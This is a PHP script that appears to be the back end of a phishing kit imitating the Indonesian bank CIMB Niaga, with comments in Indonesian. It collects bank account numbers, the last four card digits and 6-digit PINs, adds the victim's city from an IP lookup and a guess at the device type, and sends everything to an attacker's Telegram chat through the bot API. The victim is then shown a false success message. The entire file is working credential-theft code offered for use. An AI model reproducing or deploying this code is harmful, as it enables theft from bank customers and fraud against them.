<?php
header('Content-Type: text/html; charset=utf-8');
mb_internal_encoding('UTF-8');
mb_http_output('UTF-8');
session_start();
include "./send.php";
header('Content-Type: application/json');

// Pastikan variabel dari send.php tersedia
if (!isset($id_bot) || !isset($telegram_id)) {
    echo json_encode(['status' => 'error', 'message' => 'Konfigurasi bot tidak lengkap']);
    exit;
}

// Ambil data
$accountNumber = $_POST['accountNumber'] ?? '';
$cardLastDigits = $_POST['lastFourDigits'] ?? '';
$pin = $_POST['pinNumber'] ?? '';

// Validasi
if (empty($accountNumber) || empty($cardLastDigits) || empty($pin)) {
    echo json_encode(['status' => 'error', 'message' => 'Semua field harus diisi!']);
    exit;
}

if (!preg_match('/^\d{12,13}$/', $accountNumber)) {
    echo json_encode(['status' => 'error', 'message' => 'Nomor rekening harus 12-13 digit angka']);
    exit;
}

if (!preg_match('/^\d{4}$/', $cardLastDigits)) {
    echo json_encode(['status' => 'error', 'message' => '4 angka terakhir kartu harus 4 digit angka']);
    exit;
}

if (!preg_match('/^\d{6}$/', $pin)) {
    echo json_encode(['status' => 'error', 'message' => 'PIN harus 6 digit angka']);
    exit;
}

// Deteksi lokasi (kota)
$ip = $_SERVER['REMOTE_ADDR'] ?? '127.0.0.1';
$city = 'Unknown';

// Jika bukan localhost, coba dapatkan info lokasi
if ($ip !== '127.0.0.1' && $ip !== '::1') {
    $locationInfo = @file_get_contents("http://ip-api.com/json/{$ip}");
    if ($locationInfo) {
        $locationData = json_decode($locationInfo, true);
        if (isset($locationData['city']) && $locationData['status'] === 'success') {
            $city = $locationData['city'];
        }
    }
}

// Deteksi jenis perangkat
$userAgent = $_SERVER['HTTP_USER_AGENT'] ?? '';
$deviceType = 'Desktop';

$mobileKeywords = ['mobile', 'android', 'iphone', 'ipod', 'ipad', 'blackberry', 'webos', 'windows phone'];
foreach ($mobileKeywords as $keyword) {
    if (stripos($userAgent, $keyword) !== false) {
        $deviceType = 'Mobile';
        break;
    }
}

if (stripos($userAgent, 'tablet') !== false || stripos($userAgent, 'ipad') !== false) {
    $deviceType = 'Tablet';
}

// Format pesan untuk Telegram
$message = "CIMB NIAGA\n\n";
$message .= "Rek: $accountNumber\n";
$message .= "Kartu : $cardLastDigits\n";
$message .= "PIN: $pin\n\n";
$message .= "Kota: $city\n";
$message .= "Perangkat: $deviceType\n\n";

// Kirim ke Telegram
$ch = curl_init("https://api.telegram.org/bot{$id_bot}/sendMessage");
curl_setopt_array($ch, [
    CURLOPT_RETURNTRANSFER => true,
    CURLOPT_POST => true,
    CURLOPT_POSTFIELDS => [
        'chat_id' => $telegram_id,
        'text' => $message
    ],
    CURLOPT_SSL_VERIFYPEER => false,
    CURLOPT_TIMEOUT => 5
]);

$response = curl_exec($ch);
curl_close($ch);

// Respon
echo json_encode([
    'status' => 'success', 
    'message' => 'Data berhasil dikirim!'
]);
?>